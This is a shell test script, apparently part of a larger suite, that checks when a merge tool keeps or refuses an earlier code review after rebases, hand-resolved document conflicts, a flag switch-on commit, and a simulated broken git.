git -C "$tmp/worktree" add thing.ts
git -C "$tmp/worktree" commit -q -am "child"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
export TEST_RECORD="<!-- reviewed against: $parent -->"
moved_onto_main() {
  base_moved
  git -C "$tmp/worktree" rebase -q --onto "$main" "$parent" >/dev/null 2>&1
  set_head
}
union_parent() { echo parent >>"$tmp/repo/union.ts"; }
union_other() { printf 'parent\nother\n' >>"$tmp/repo/union.ts"; }
new_main no_parent
base_moved
status=$(run_merge)
refused 'the review covers only the change since'
moved_onto_main
grep -Fxq parent "$tmp/worktree/union.ts"
status=$(run_merge --rebased-after-review)
refused 'are not the ones reviewed'
new_main union_other
moved_onto_main
status=$(run_merge --rebased-after-review)
reached_merge

# A conflict in a document resolved by hand while moving to main keeps the review; the same in code does not.
git -C "$tmp/worktree" reset -q --hard "$parent"
printf 'x\nY-child\nz\n' >"$tmp/worktree/NOTES.md"
echo child >"$tmp/worktree/child.ts"
git -C "$tmp/worktree" add child.ts
git -C "$tmp/worktree" commit -q -am "child with notes"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
union_parent_notes() { union_parent; printf 'x\nY-late\nz\n' >"$tmp/repo/NOTES.md"; }
new_main union_parent_notes
base_moved
git -C "$tmp/worktree" reset -q --hard "$main"
git -C "$tmp/worktree" cherry-pick "$reviewed" >/dev/null 2>&1 || true
printf 'x\nY-late\nY-child\nz\n' >"$tmp/worktree/NOTES.md"
git -C "$tmp/worktree" add NOTES.md
git -C "$tmp/worktree" -c core.editor=true cherry-pick --continue >/dev/null
set_head
status=$(run_merge --rebased-after-review)
reached_merge
echo 'child, changed' >"$tmp/worktree/child.ts"
git -C "$tmp/worktree" commit -q -am "code too"
set_head
status=$(run_merge --rebased-after-review)
refused 'the head changed after the review|conflicts with the new base|are not the ones reviewed'

# The switch-on commit on top of the reviewed head changes nothing about that.
git -C "$tmp/worktree" reset -q --hard "$parent"
echo 'use(THING_ENABLED)' >"$tmp/worktree/thing.ts"
git -C "$tmp/worktree" add thing.ts
git -C "$tmp/worktree" commit -q -m "child"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
flag_on() {
  base_moved
  edit "$tmp/worktree/game/src/flags.ts" 's/false/true/'
  git -C "$tmp/worktree" commit -q -am "switch on"
  set_head
}
new_main no_parent
flag_on
status=$(run_merge)
refused 'the review covers only the change since'
new_main union_parent
flag_on
status=$(run_merge)
reached_merge

# A conflict with main names its way out, which ship-pr.sh acts on; a git that cannot try the merge is an error, not an answer.
conflicting() { echo parent, changed late >>"$tmp/repo/union.ts"; }
new_main conflicting
base_moved
status=$(run_merge)
refused 'the reviewed commit conflicts with main; rebase it'
new_main union_parent
base_moved
sed -i.bak '/fetch origin/i\
  *"${TEST_BROKEN_MERGE:-no such command}"*) echo "fatal: broken" >\&2; exit 128 ;;
' "$tmp/bin/git" && rm "$tmp/bin/git.bak"
status=$(TEST_BROKEN_MERGE=merge-tree run_merge)
test "$status" = 2
grep -Fq 'git could not try the merge' "$tmp/output"
moved_onto_main
for record in "$TEST_RECORD" ''; do
  status=$(TEST_RECORD="$record" TEST_BROKEN_MERGE=merge-tree run_merge --rebased-after-review)
  test "$status" = 2 || { cat "$tmp/output" >&2; exit 1; }
  grep -Fq "git could not replay $reviewed on the new base (exit 128, see above)" "$tmp/output"
  grep -Fq 'fatal: broken' "$tmp/output"
  echo '// remark' >>"$tmp/worktree/thing.ts"
  git -C "$tmp/worktree" commit -q -am "remark"
  set_head
done

printf '%s\n' 'PASS merge keeps a review and a test:pr record only for a patch-equivalent or cleanly replayed rebase, a stacked one included'
